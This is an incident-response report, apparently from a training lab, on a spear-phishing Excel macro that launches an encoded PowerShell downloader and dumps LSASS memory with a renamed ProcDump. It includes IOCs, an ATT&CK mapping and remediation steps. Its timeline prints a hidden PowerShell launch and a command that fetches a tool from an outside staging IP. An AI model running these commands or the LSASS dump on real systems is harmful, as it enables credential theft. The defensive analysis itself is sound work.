# [CASE-02] Spear-Phishing Macro ➔ Encoded PowerShell ➔ LSASS Credential Dump

| Field | Value |
|---|---|
| **Case ID** | `CASE-02` (Simulated Lab Scenario) |
| **Severity / Verdict** | `CRITICAL` — `True Positive` |
| **Affected Asset(s)** | `wkstn-fin-04` (`10.0.15.44`, Windows 11 Enterprise) |
| **Attack Vector** | Malicious Office `.xlsm` attachment via phishing email |
| **Log Sources Analyzed** | Email Gateway Logs, Sysmon (EID 1, 3, 10, 11), PowerShell Operational (EID 4104) |

---

## 1. Executive Summary
A finance user (`jdoe`) opened an invoice attachment (`Invoice_Q4_2026.xlsm`) from an external spoofed sender. Enabling macros caused `EXCEL.EXE` to spawn an encoded PowerShell downloader, which fetched `procdump64.exe` into `C:\Users\Public\` and dumped `lsass.exe` memory to harvest NTLM hashes and Kerberos tickets.

---

## 2. Attack Timeline (UTC)
| Time (UTC) | Source | Event / Command / Artifact | Stage |
|---|---|---|---|
| `03:10:02` | Email Gateway | Delivered `Invoice_Q4_2026.xlsm` from `billing@supplier-pay-notice.xyz` to `jdoe` | Initial Access (`T1566.001`) |
| `03:14:19` | Sysmon EID 1 | `EXCEL.EXE` ➔ `powershell.exe -NoP -W Hidden -enc aQBlAHgAIAAo...` | Execution (`T1059.001`) |
| `03:14:22` | PowerShell 4104 | Decoded ScriptBlock: `Invoke-WebRequest http://203.0.113.55/pd.exe -OutFile C:\Users\Public\pd.exe` | Ingress Tool Transfer (`T1105`) |
| `03:14:30` | Sysmon EID 10 | `C:\Users\Public\pd.exe` opened `C:\Windows\System32\lsass.exe` (`GrantedAccess: 0x1fffff`) | Credential Access (`T1003.001`) |
| `03:14:32` | Sysmon EID 11 | Created `C:\Users\Public\lsass.dmp` (48 MB) | Collection |

---

## 3. Root Cause Analysis
1. Macro execution from Internet-downloaded Office files was not blocked by Group Policy (`Mark of the Web` / Attack Surface Reduction rules disabled on `wkstn-fin-04`).
2. User `jdoe` had local administrator privileges on the workstation, allowing `pd.exe` to acquire `SeDebugPrivilege` and dump `lsass.exe` (Credential Guard / PPL `RunAsPPL` not enabled).

---

## 4. Indicators of Compromise (IOCs)
| Type | Indicator | Context |
|---|---|---|
| `Email` | `billing@supplier-pay-notice.xyz` | Phishing sender |
| `IPv4` | `203.0.113.55` | Payload staging server (RFC 5737 lab IP) |
| `File` | `C:\Users\Public\pd.exe` | Renamed ProcDump binary |
| `File` | `C:\Users\Public\lsass.dmp` | Staged LSASS memory dump |

---

## 5. MITRE ATT&CK Mapping
| Tactic | Technique ID | Technique Name | Observed Evidence |
|---|---|---|---|
| Initial Access | `T1566.001` | Spearphishing Attachment | `Invoice_Q4_2026.xlsm` |
| Execution | `T1059.001` | PowerShell | `EXCEL.EXE` ➔ encoded `powershell.exe` |
| Command & Control | `T1105` | Ingress Tool Transfer | Downloaded `pd.exe` from `203.0.113.55` |
| Credential Access | `T1003.001` | LSASS Memory | Sysmon EID 10 `GrantedAccess: 0x1fffff` |

---

## 6. Containment, Eradication & Remediation
- **Containment:** Network-isolate `wkstn-fin-04`; revoke active sessions and reset passwords for `jdoe` and any cached privileged accounts; purge phishing email from all mailboxes.
- **Eradication:** Delete `pd.exe`, `lsass.dmp`, and `Invoice_Q4_2026.xlsm`; re-image host.
- **Remediation:** Remove local admin rights from standard users; enable LSA Protection (`RunAsPPL=1`) & Credential Guard; enforce ASR rule *"Block Office applications from creating child processes"*.
